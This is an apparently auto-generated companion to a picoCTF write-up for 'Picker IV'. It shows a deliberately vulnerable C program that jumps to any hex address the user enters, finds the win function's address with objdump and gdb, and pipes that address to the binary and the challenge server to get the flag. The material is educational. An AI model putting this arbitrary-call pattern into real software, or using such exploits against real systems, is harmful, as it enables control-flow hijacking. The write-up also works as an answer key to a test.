# Picker IV

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-338DF986ACC052A6`
> Repository: Cajac/picoCTF-Writeups
> Original path: Challenge_Library_Exclusive/Binary_Exploitation/Picker_IV.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/Challenge_Library_Exclusive/Binary_Exploitation/Picker_IV.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/403

## Concept

Challenge link: https://learn.cylabacademy.org/library/403

## Objective

Reproduce the documented solution for Picker IV and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Study the source code
- Study the source code (command 2)
- Finding out the address of win

## Tools

netcat, python, gdb, objdump, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/403

**Expected:** Level: Medium
Points: 100
Tags: Challenge Library Exclusive, Binary Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: LT 'SYREAL' JONES

Description:
Can you figure out how this program works to get the flag?

Connect to the program with netcat:
`$ nc saturn.picoctf.net 64448`

The program's source code can be downloaded here. The binary can be downloaded here.
 
Hints:
1. With Python, there are no binaries. With compiled languages like C, there is source code, and there are binaries.  
   Binaries are created from source code, they are a conversion from the human-readable source code, to the highly  
   efficient machine language, in this case: x86_64.
2. How can you find the address that win is at?

### exploitation: Study the source code

The main function of the program look like this The input (variable val) is interpreted as a hex memory address and the function at that address is called. And there is a win function that prints the flag which we are expected to call. Now, all we need to do is to find the address of the win function.

```c
int main() {
  signal(SIGSEGV, print_segf_message);
  setvbuf(stdout, NULL, _IONBF, 0); // _IONBF = Unbuffered

  unsigned int val;
  printf("Enter the address in hex to jump to, excluding '0x': ");
  scanf("%x", &val);
  printf("You input 0x%x\n", val);
 
  void (*foo)(void) = (void (*)())val;
  foo();
}
```

### exploitation: Study the source code (command 2)

The main function of the program look like this The input (variable val) is interpreted as a hex memory address and the function at that address is called. And there is a win function that prints the flag which we are expected to call. Now, all we need to do is to find the address of the win function.

```c
int win() {
  FILE *fptr;
  char c;

  printf("You won!\n");
  // Open file
  fptr = fopen("flag.txt", "r");
  if (fptr == NULL)
  {
      printf("Cannot open file.\n");
      exit(0);
  }

  // Read contents from file
  c = fgetc(fptr);
  while (c != EOF)
  {
      printf ("%c", c);
      c = fgetc(fptr);
  }

  printf("\n");
  fclose(fptr);
}
```

### analysis: Finding out the address of win

We need to find the virtual address of the win function. This can be done with objdump like this Or with gdb and the -ex parameter to execute gdb commands like this

```bash
┌──(kali㉿kali)-[/picoCTF/picoGym/Reverse_Engineering/Picker_IV]
└─$ objdump -t picker-IV | grep -i win
000000000040129e g     F .text  0000000000000096              win
```

### analysis: Finding out the address of win (command 2)

We need to find the virtual address of the win function. This can be done with objdump like this Or with gdb and the -ex parameter to execute gdb commands like this

```bash
┌──(kali㉿kali)-[/picoCTF/picoGym/Reverse_Engineering/Picker_IV]
└─$ gdb -q -ex "info functions" -ex "quit" picker-IV | grep -i win
0x000000000040129e  win
```

### exploitation: Write an exploit and try it locally

In this case our exploit is super easy. We just print the hex address and pipe it to the program Since there isn't any flag.txt file locally we get an error message, but otherwise it works.

```bash
┌──(kali㉿kali)-[/picoCTF/picoGym/Reverse_Engineering/Picker_IV]
└─$ echo "40129e" | ./picker-IV
Enter the address in hex to jump to, excluding '0x': You input 0x40129e
You won!
Cannot open file.
```

### flag_recovery: Connect to the server and get the flag

Finally, let's send our tiny exploit to the server For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/picoCTF/picoGym/Reverse_Engineering/Picker_IV]
└─$ echo "40129e" | nc saturn.picoctf.net 64448
Enter the address in hex to jump to, excluding '0x': You input 0x40129e
You won!
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `Challenge_Library_Exclusive/Binary_Exploitation/Picker_IV.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/Challenge_Library_Exclusive/Binary_Exploitation/Picker_IV.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
